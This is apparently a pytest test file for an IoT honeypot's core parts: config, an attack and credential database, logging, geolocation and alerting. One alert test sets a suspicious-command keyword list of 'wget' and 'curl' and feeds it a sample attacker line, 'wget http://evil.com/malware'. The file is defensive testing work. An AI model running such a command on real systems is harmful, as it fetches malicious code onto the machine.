"""
Tests for Core Components
"""

import asyncio
import os
import pytest
import tempfile
import yaml
from unittest.mock import Mock, patch, AsyncMock

import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).parent.parent))


class TestConfig:
    """Tests for configuration management."""
    
    @pytest.fixture
    def temp_config(self):
        """Create a temporary config file."""
        config_data = {
            'general': {
                'name': 'Test Honeypot',
                'log_level': 'DEBUG'
            },
            'protocols': {
                'http': {
                    'enabled': True,
                    'port': 8080
                },
                'telnet': {
                    'enabled': False,
                    'port': 2323
                }
            },
            'devices': {
                'ip_camera': {
                    'enabled': True,
                    'brand': 'TestCam'
                }
            },
            'database': {
                'path': './test.db'
            }
        }
        
        with tempfile.NamedTemporaryFile(mode='w', suffix='.yaml', delete=False) as f:
            yaml.dump(config_data, f)
            return f.name
    
    def test_config_load(self, temp_config):
        """Test config loading from file."""
        from src.core.config import Config
        
        # Reset singleton
        Config._instance = None
        
        config = Config(temp_config)
        
        assert config.get('general.name') == 'Test Honeypot'
        assert config.get('general.log_level') == 'DEBUG'
        
        # Cleanup
        os.unlink(temp_config)
    
    def test_config_get_with_default(self, temp_config):
        """Test config get with default value."""
        from src.core.config import Config
        
        Config._instance = None
        config = Config(temp_config)
        
        assert config.get('nonexistent.key', 'default') == 'default'
        
        os.unlink(temp_config)
    
    def test_is_protocol_enabled(self, temp_config):
        """Test protocol enabled check."""
        from src.core.config import Config
        
        Config._instance = None
        config = Config(temp_config)
        
        assert config.is_protocol_enabled('http') == True
        assert config.is_protocol_enabled('telnet') == False
        
        os.unlink(temp_config)
    
    def test_get_all_enabled_protocols(self, temp_config):
        """Test getting all enabled protocols."""
        from src.core.config import Config
        
        Config._instance = None
        config = Config(temp_config)
        
        enabled = config.get_all_enabled_protocols()
        
        assert 'http' in enabled
        assert 'telnet' not in enabled
        
        os.unlink(temp_config)


class TestDatabase:
    """Tests for database operations."""
    
    @pytest.fixture
    def temp_db(self):
        """Create a temporary database."""
        from src.logging.database import Database
        
        with tempfile.TemporaryDirectory() as tmpdir:
            db_path = os.path.join(tmpdir, 'test.db')
            
            # Reset singleton
            Database._instance = None
            
            db = Database(db_path)
            
            # Initialize synchronously for testing
            import sqlite3
            db._connection = sqlite3.connect(db_path, check_same_thread=False)
            db._connection.row_factory = sqlite3.Row
            db._create_tables()
            
            yield db
            
            if db._connection:
                db._connection.close()
    
    def test_log_attack(self, temp_db):
        """Test logging an attack."""
        attack_id = temp_db.log_attack({
            'source_ip': '192.168.1.100',
            'source_port': 12345,
            'protocol': 'http',
            'attack_type': 'brute_force',
            'payload': 'test payload'
        })
        
        assert attack_id > 0
    
    def test_log_credentials(self, temp_db):
        """Test logging credentials."""
        cred_id = temp_db.log_credentials(
            username='admin',
            password='password123',
            source_ip='192.168.1.100',
            protocol='telnet'
        )
        
        assert cred_id > 0
    
    def test_log_command(self, temp_db):
        """Test logging a command."""
        cmd_id = temp_db.log_command(
            source_ip='192.168.1.100',
            protocol='ssh',
            command='ls -la',
            is_suspicious=False
        )
        
        assert cmd_id > 0
    
    def test_get_attacks(self, temp_db):
        """Test retrieving attacks."""
        # Log some attacks first
        temp_db.log_attack({
            'source_ip': '10.0.0.1',
            'protocol': 'http',
            'attack_type': 'test'
        })
        temp_db.log_attack({
            'source_ip': '10.0.0.2',
            'protocol': 'telnet',
            'attack_type': 'test'
        })
        
        attacks = temp_db.get_attacks(limit=10)
        
        assert len(attacks) >= 2
    
    def test_get_statistics(self, temp_db):
        """Test getting statistics."""
        stats = temp_db.get_statistics()
        
        assert 'total_attacks' in stats
        assert 'total_credentials' in stats
        assert 'total_sessions' in stats


class TestHoneypotLogger:
    """Tests for logging functionality."""
    
    def test_logger_initialization(self):
        """Test logger initializes correctly."""
        from src.logging.logger import HoneypotLogger
        
        # Reset singleton
        HoneypotLogger._instance = None
        
        logger = HoneypotLogger(level='DEBUG')
        
        assert logger._initialized == True
    
    def test_log_methods(self):
        """Test various log methods don't raise errors."""
        from src.logging.logger import HoneypotLogger
        
        HoneypotLogger._instance = None
        logger = HoneypotLogger()
        
        # These should not raise
        logger.debug("Debug message")
        logger.info("Info message")
        logger.warning("Warning message")
        logger.error("Error message")
        logger.connection('http', '192.168.1.1', 8080)
        logger.attack('http', '192.168.1.1', 'brute_force')
        logger.credential('telnet', '192.168.1.1', 'admin', 'password')


class TestGeoLocation:
    """Tests for geolocation service."""
    
    def test_private_ip_detection(self):
        """Test private IP detection."""
        from src.logging.geolocation import GeoLocationService
        
        GeoLocationService._instance = None
        service = GeoLocationService()
        
        assert service._is_private_ip('192.168.1.1') == True
        assert service._is_private_ip('10.0.0.1') == True
        assert service._is_private_ip('172.16.0.1') == True
        assert service._is_private_ip('127.0.0.1') == True
        assert service._is_private_ip('8.8.8.8') == False
    
    def test_lookup_private_ip(self):
        """Test lookup returns empty for private IP."""
        from src.logging.geolocation import GeoLocationService
        
        GeoLocationService._instance = None
        service = GeoLocationService()
        
        result = service.lookup('192.168.1.1')
        
        assert result['country'] is None


class TestAlertManager:
    """Tests for alert management."""
    
    @pytest.fixture
    def alert_manager(self):
        """Create alert manager for testing."""
        from src.alerts.alert_manager import AlertManager
        
        config = {
            'enabled': True,
            'thresholds': {
                'login_attempts': 3,
                'attack_frequency': 5
            }
        }
        
        return AlertManager(config)
    
    def test_create_alert(self, alert_manager):
        """Test alert creation."""
        alert = alert_manager.create_alert(
            alert_type='test_alert',
            severity='high',
            source_ip='192.168.1.1',
            protocol='http',
            message='Test alert message'
        )
        
        assert alert is not None
        assert alert.alert_type == 'test_alert'
        assert alert.severity == 'high'
    
    def test_get_alerts(self, alert_manager):
        """Test getting alerts."""
        # Create some alerts
        alert_manager.create_alert(
            alert_type='test1',
            severity='low',
            source_ip='10.0.0.1',
            protocol='http',
            message='Test 1'
        )
        alert_manager.create_alert(
            alert_type='test2',
            severity='high',
            source_ip='10.0.0.2',
            protocol='telnet',
            message='Test 2'
        )
        
        alerts = alert_manager.get_alerts()
        
        assert len(alerts) >= 2
    
    def test_check_suspicious_command(self, alert_manager):
        """Test suspicious command alert."""
        alert_manager.thresholds['suspicious_commands'] = ['wget', 'curl']
        
        alert = alert_manager.check_suspicious_command(
            source_ip='10.0.0.1',
            protocol='telnet',
            command='wget http://evil.com/malware'
        )
        
        assert alert is not None
        assert alert.alert_type == 'suspicious_command'
    
    def test_statistics(self, alert_manager):
        """Test getting statistics."""
        stats = alert_manager.get_statistics()
        
        assert 'total_alerts' in stats
        assert 'by_severity' in stats
        assert 'by_type' in stats


if __name__ == '__main__':
    pytest.main([__file__, '-v'])

